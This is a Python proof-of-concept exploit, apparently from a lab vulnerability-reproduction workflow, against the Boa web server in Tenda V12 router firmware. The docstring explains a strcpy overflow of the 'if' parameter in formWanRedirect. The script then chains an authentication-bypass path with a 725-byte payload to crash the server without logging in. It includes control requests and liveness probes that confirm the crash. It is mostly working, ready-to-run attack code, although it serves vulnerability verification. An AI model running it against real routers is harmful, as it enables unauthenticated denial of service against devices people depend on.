#!/usr/bin/env python3
"""VULN-v12-sweep2-formwanredirect-if -- Tenda V12 V56.1.1.11
/boaform/formWanRedirect "if" parameter global-buffer overflow (Boa crash).

Component: vendor /bin/boa (Boa/0.93.15, unmodified MIPS32 big-endian), handler
formWanRedirect @ 0x4b2eac (registered via boaFormDefine as /boaform/formWanRedirect).

Root cause (static, from work/rootfs/bin/boa):
  0x4b2f20  jalr  boaGetVar(req, "if", "")
  0x4b2f34  lb    $t8, ($t8); beqz 0x4b2f60    ; if[0] != 0
  0x4b2f40  lw    $t8, GOT->0x530000
  0x4b2f44  addiu $a0, $t8, 0xb48               ; dst = global 0x530b48
  0x4b2f48  lw    $a1, 0x1c($fp)                ; src = if value
  0x4b2f54  jalr  strcpy                        ; unbounded copy into global BSS

  The destination global 0x530b48 is the selected WAN-interface name read by
  getWanIfDisplay() (strncmp(0x530b48, "ptm"|"eth"|"pon", 3) at 0x4b2d84 /
  0x4b2de0 / 0x4b2e3c) and formEth()/initPageWaneth(); its declared size is not
  retained in the stripped symtab (nearest named symbols: dbg_enable@0x530a80,
  eth@0x530b90), but it is a fixed global, and strcpy writes arbitrary-length
  user input past it.  Adjacent globals include mime_type@0x530d00 (256 B) and
  alias_hashtable@0x530e00 (68 B).

Reachability: the ordinary path /boaform/formWanRedirect is gated by Boa's
"Auth /boaform/admin" rule (unauthenticated POST -> 302 /admin/login.asp, the
handler never runs).  The auth_authorize prefix-boundary flaw
(REPORT-VULN-v12-misc-authbypass.md) lets the same handler run with no session
through /boaform/adminX/boaform/admin/formWanRedirect (handleForm() takes the
handler name with strstr(path, "/boaform/admin/")).  The handler itself has no
auth check.

Measured threshold (this report): if=724 B -> Boa alive; if=725 B -> Boa dies
(the handler still returns HTTP 200, then the qemu boa process is gone; the
next GET /admin/login.asp connect-failed - confirmed by /busybox ps showing
only configd alive).

Flow of this PoC (every request carries the X-Repro-Nonce header):
  0. baseline: GET /admin/login.asp -> 200
  1. setup: GET /easySet.html -> 302 login (lab starts unauthenticated)
  2. control A: unauth POST /boaform/formWanRedirect with if=725B -> 302 login;
     Boa stays alive (the handler did not run)
  3. control B (boundary): bypass path with if = "A"*724 -> HTTP 200, Boa alive
  4. trigger: bypass path with if = "A"*725 -> HTTP 200, then Boa is dead
  5. 3 confirmation probes: GET /admin/login.asp connect-failed

Note: after the trigger Boa is dead and the lab container must be restarted
(docker restart <container>) before running this PoC again.

Usage:
    python3 poc/vuln-v12-sweep2-formwanredirect-if.py --target http://127.0.0.1:57000
    python3 poc/vuln-v12-sweep2-formwanredirect-if.py --target 127.0.0.1 --port 57000
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DIRECT_PATH = "/boaform/formWanRedirect"
BYPASS_PATH = "/boaform/adminX/boaform/admin/formWanRedirect"
DST_GLOBAL = 0x530b48
SAFE_LEN = 724      # control: Boa stays alive
TRIGGER_LEN = 725   # trigger: Boa dies after responding 200


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=8):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def get(host, port, path, timeout=4):
    return http_raw(host, port, "GET", path, timeout=timeout)


def is_alive(host, port, timeout=1.5):
    r, _ = get(host, port, "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d path=%s" % (host, port, DIRECT_PATH))

    checks = Checks()

    # 0. baseline: Boa must be up (the lab is restarted after a crash)
    if not checks.add("baseline: GET /admin/login.asp -> 200 (Boa alive)",
                      is_alive(host, port, timeout=4)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # 1. start unauthenticated
    r, err = get(host, port, "/easySet.html")
    checks.add("setup: lab starts unauthenticated (GET /easySet.html -> 302 login)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location,
               "status=%s location=%s" % (r.status if r else None,
                                          r.location if r else err))

    fields = {"if": "A" * TRIGGER_LEN}

    # 2. control A: direct path is gated by Boa (handler does not run)
    r, err = post_form(host, port, DIRECT_PATH, fields)
    checks.add("control A: unauth POST /boaform/formWanRedirect -> 302 login (handler not reached)",
               r is not None and r.status == 302 and "/admin/login.asp" in r.location
               and is_alive(host, port),
               "status=%s location=%s %s" % (r.status if r else None,
                                             r.location if r else "", err or ""))

    # 3. control B: boundary length 724 -> 200, Boa alive
    fields_b = {"if": "A" * SAFE_LEN}
    r, err = post_form(host, port, BYPASS_PATH, fields_b)
    ok_b = (r is not None and r.status == 200 and is_alive(host, port))
    checks.add("control B: bypass path + if=%d B (boundary) -> 200, Boa alive"
               % SAFE_LEN, ok_b,
               "status=%s len=%s %s" % (r.status if r else None,
                                        len(r.raw) if r else 0, err or ""))

    # 4. trigger: 725 bytes -> global BSS overwritten past mime_type/alias_hashtable
    r, err = post_form(host, port, BYPASS_PATH, fields)
    got200 = (r is not None and r.status == 200)
    dead_now = not is_alive(host, port, timeout=2.0)
    checks.add("trigger: bypass path + if=%d B -> 200 response, then Boa dead"
               % TRIGGER_LEN, got200 and dead_now,
               "status=%s raw=%d alive=%s err=%s" % (r.status if r else None,
                                                     len(r.raw) if r else 0,
                                                     not dead_now, err or ""))

    # 5. the Boa process is gone: subsequent requests fail
    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("trigger 后 Boa 进程死亡（GET /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items, "trigger_len": TRIGGER_LEN,
                          "safe_len": SAFE_LEN}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formWanRedirect boaGetVar('if') -> strcpy@0x4b2f54(dst=global 0x530b48, src=if) no length "
        "check; controlA direct path 302 login (blocked); controlB if=724B -> 200 alive; "
        "trigger via /boaform/adminX/boaform/admin/formWanRedirect if=725B -> 200 then Boa dead "
        "(3x GET /admin/login.asp connect-failed)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formWanRedirect overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
